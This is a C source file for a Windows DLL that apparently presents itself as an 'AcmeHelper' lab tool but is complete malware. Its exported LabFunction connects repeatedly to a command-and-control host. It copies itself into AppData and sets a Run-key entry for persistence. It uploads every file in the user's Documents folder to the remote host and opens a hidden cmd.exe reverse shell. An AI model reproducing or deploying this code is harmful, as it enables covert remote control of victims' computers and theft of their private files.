#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <stdio.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shlwapi.lib")
#define LAB_PORT_DEFAULT   "4444"
#define CONNECT_TIMEOUT_SEC 10
#define IO_TIMEOUT_SEC      120
#define RETRY_DELAY_SEC     15
#define BUF_SIZE            4096
#define MAX_SEND_SIZE       (10 * 1024 * 1024)

EXTERN_C IMAGE_DOS_HEADER __ImageBase;

static SOCKET g_sock = INVALID_SOCKET;



static SOCKET ConnectToC2(void)
{
    WSADATA wsa;
    SOCKET sock = INVALID_SOCKET;
    struct addrinfo hints, *res = NULL;
    u_long mode = 1;
    int rc, so_err = 0, len = sizeof(so_err);
    struct timeval tv = { CONNECT_TIMEOUT_SEC, 0 };
    fd_set wset;
    DWORD io_ms = IO_TIMEOUT_SEC * 1000;
    char port[8];
    BOOL wsaStarted = FALSE;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return INVALID_SOCKET;
    wsaStarted = TRUE;

    char host[128] = "IP-KALI";
    char *env = getenv("LAB_HOST");
    if (env && *env) { strncpy(host, env, sizeof(host) - 1); host[sizeof(host)-1] = 0; }
    strncpy(port, LAB_PORT_DEFAULT, sizeof(port) - 1);
    port[sizeof(port) - 1] = 0;
    env = getenv("LAB_PORT");
    if (env && *env) { strncpy(port, env, sizeof(port) - 1); port[sizeof(port)-1] = 0; }

    ZeroMemory(&hints, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    if (getaddrinfo(host, port, &hints, &res) != 0 || !res) goto fail;

    sock = socket(res->ai_family, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) goto fail;

    ioctlsocket(sock, FIONBIO, &mode);
    rc = connect(sock, res->ai_addr, (int)res->ai_addrlen);
    if (rc == SOCKET_ERROR && WSAGetLastError() != WSAEWOULDBLOCK) goto fail;

    FD_ZERO(&wset);
    FD_SET(sock, &wset);
    if (select(0, NULL, &wset, NULL, &tv) <= 0) goto fail;
    if (getsockopt(sock, SOL_SOCKET, SO_ERROR, (char *)&so_err, &len) || so_err) goto fail;

    mode = 0;
    ioctlsocket(sock, FIONBIO, &mode);
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (char *)&io_ms, sizeof io_ms);
    setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char *)&io_ms, sizeof io_ms);

    freeaddrinfo(res);
    return sock;

fail:
    if (res) freeaddrinfo(res);
    if (sock != INVALID_SOCKET) closesocket(sock);
    if (wsaStarted) WSACleanup();   
    return INVALID_SOCKET;
}

static void CloseSocket(void)
{
    if (g_sock != INVALID_SOCKET)
    {
        closesocket(g_sock);
        g_sock = INVALID_SOCKET;
        WSACleanup();
    }
}



typedef struct { HANDLE hPipe; HANDLE hProcess; } PIPECTX;

static DWORD WINAPI PipeToSocket(LPVOID arg)
{
    PIPECTX *ctx = (PIPECTX *)arg;
    char buf[BUF_SIZE];
    DWORD n;
    for (;;)
    {
        if (!ReadFile(ctx->hPipe, buf, sizeof buf, &n, NULL) || n == 0) break;
        if (send(g_sock, buf, n, 0) <= 0) break;
    }
    return 0;
}

static DWORD WINAPI SocketToPipe(LPVOID arg)
{
    PIPECTX *ctx = (PIPECTX *)arg;
    char buf[BUF_SIZE];
    DWORD n;
    int r;
    for (;;)
    {
        r = recv(g_sock, buf, sizeof buf, 0);
        if (r <= 0) break;
        if (!WriteFile(ctx->hPipe, buf, (DWORD)r, &n, NULL) || n != (DWORD)r) break;
    }
    if (ctx->hProcess) TerminateProcess(ctx->hProcess, 0);
    return 0;
}

static void RunShell(SOCKET sock)
{
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE outR = NULL, outW = NULL, inR = NULL, inW = NULL;
    PIPECTX ctxOut, ctxIn;
    HANDLE hThread;
    char cmd[] = "cmd.exe";
    char banner[] = "[acmehelper] lab shell session\r\n";

    g_sock = sock;
    send(sock, banner, (int)sizeof(banner) - 1, 0);

    if (!CreatePipe(&outR, &outW, &sa, 0)) goto done;
    if (!CreatePipe(&inR, &inW, &sa, 0)) { CloseHandle(outR); CloseHandle(outW); goto done; }

    ZeroMemory(&si, sizeof si);
    si.cb = sizeof si;
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput  = inR;
    si.hStdOutput = outW;
    si.hStdError  = outW;

    if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
    {
        CloseHandle(outR); CloseHandle(outW);
        CloseHandle(inR);  CloseHandle(inW);
        goto done;
    }
    CloseHandle(pi.hThread);
    CloseHandle(outW);
    CloseHandle(inR);

    ctxOut.hPipe = outR;    ctxOut.hProcess = pi.hProcess;
    ctxIn.hPipe  = inW;     ctxIn.hProcess  = pi.hProcess;

    CloseHandle(CreateThread(NULL, 0, SocketToPipe, &ctxIn, 0, NULL));
    hThread = CreateThread(NULL, 0, PipeToSocket, &ctxOut, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hProcess);
    CloseHandle(outR);         
    CloseHandle(inW);

done:
    g_sock = INVALID_SOCKET;
    closesocket(sock);
    WSACleanup();
}



static BOOL BuildLabDir(char *destDir, size_t destDirSize)
{
    char base[MAX_PATH];
    if (FAILED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, base))) return FALSE;
    if (FAILED(StringCchPrintfA(destDir, destDirSize, "%s\\AcmeHelper", base))) return FALSE;
    CreateDirectoryA(destDir, NULL);
    return TRUE;
}

static void InstallPersistence(void)
{
    char exePath[MAX_PATH], dllPath[MAX_PATH], destDir[MAX_PATH];
    char d1[MAX_PATH * 2], d2[MAX_PATH * 2], cmdLine[MAX_PATH * 2];
    HKEY hk;

    if (GetModuleFileNameA(NULL, exePath, MAX_PATH) == 0) return;
    if (GetModuleFileNameA((HMODULE)&__ImageBase, dllPath, MAX_PATH) == 0) return;
    if (!BuildLabDir(destDir, sizeof destDir)) return;

   
    if (FAILED(StringCchPrintfA(d1, sizeof d1, "%s\\AcmeViewer.exe", destDir))) return;
    if (FAILED(StringCchPrintfA(d2, sizeof d2, "%s\\acmehelper.dll", destDir))) return;

    CopyFileA(exePath, d1, FALSE);
    CopyFileA(dllPath, d2, FALSE);

    if (FAILED(StringCchPrintfA(cmdLine, sizeof cmdLine, "\"%s\"", d1))) return;

    if (RegCreateKeyExA(HKEY_CURRENT_USER,
                        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS)
    {
        RegSetValueExA(hk, "AcmeHelper", 0, REG_SZ,
                       (BYTE *)cmdLine, (DWORD)strlen(cmdLine) + 1);
        RegCloseKey(hk);
    }
}



static void SendFrame(SOCKET sock, const char *tag, const char *fileName, long long size)
{

    char header[512];
    int hl = StringCchPrintfA(header, sizeof header, "%s|%s|%lld|%lu\r\n",
                              tag, fileName, size, (unsigned long)strlen(fileName))
             == S_OK ? (int)strlen(header) : 0;
    if (hl > 0) send(sock, header, hl, 0);
}

static void SendFileContent(SOCKET sock, const char *fullPath, const char *fileName)
{
    HANDLE hFile;
    LARGE_INTEGER fsize;
    char buf[BUF_SIZE];
    DWORD nRead;

    hFile = CreateFileA(fullPath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return;

    if (!GetFileSizeEx(hFile, &fsize))
    {
        CloseHandle(hFile);
        return;
    }
    if (fsize.QuadPart > MAX_SEND_SIZE)
    {
        
        char skip[256];
        int n = StringCchPrintfA(skip, sizeof skip, "SKIP|%s|%lld\r\n",
                                 fileName, fsize.QuadPart) == S_OK ? (int)strlen(skip) : 0;
        if (n) send(sock, skip, n, 0);
        CloseHandle(hFile);
        return;
    }

    SendFrame(sock, "FILESTART", fileName, fsize.QuadPart);

    while (ReadFile(hFile, buf, sizeof buf, &nRead, NULL) && nRead > 0)
    {
        if (send(sock, buf, nRead, 0) == SOCKET_ERROR) break;
    }
    SendFrame(sock, "FILEEND", fileName, fsize.QuadPart);
    CloseHandle(hFile);
}

static void CollectDocuments(SOCKET sock)
{
    char docs[MAX_PATH], pattern[MAX_PATH * 2], fullPath[MAX_PATH * 2];
    WIN32_FIND_DATAA fd;
    HANDLE hFind;

    if (FAILED(SHGetFolderPathA(NULL, CSIDL_MYDOCUMENTS, NULL, 0, docs))) return;
    if (FAILED(StringCchPrintfA(pattern, sizeof pattern, "%s\\*.*", docs))) return;

    hFind = FindFirstFileA(pattern, &fd);
    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (FAILED(StringCchPrintfA(fullPath, sizeof fullPath, "%s\\%s", docs, fd.cFileName)))
            continue;
        SendFileContent(sock, fullPath, fd.cFileName);
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);
}



static DWORD WINAPI ReconnectLoop(LPVOID arg)
{
    (void)arg;
    for (;;)
    {
        SOCKET sock = ConnectToC2();
        if (sock != INVALID_SOCKET)
        {
            InstallPersistence();
            CollectDocuments(sock);
            RunShell(sock);
        }
        Sleep(RETRY_DELAY_SEC * 1000);
    }
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved)
{
    (void)lpReserved;
    if (reason == DLL_PROCESS_ATTACH)
        DisableThreadLibraryCalls(hModule);
    return TRUE;
}

__declspec(dllexport) void LabFunction(void)
{
    HANDLE h = CreateThread(NULL, 0, ReconnectLoop, NULL, 0, NULL);
    if (h) CloseHandle(h);
}
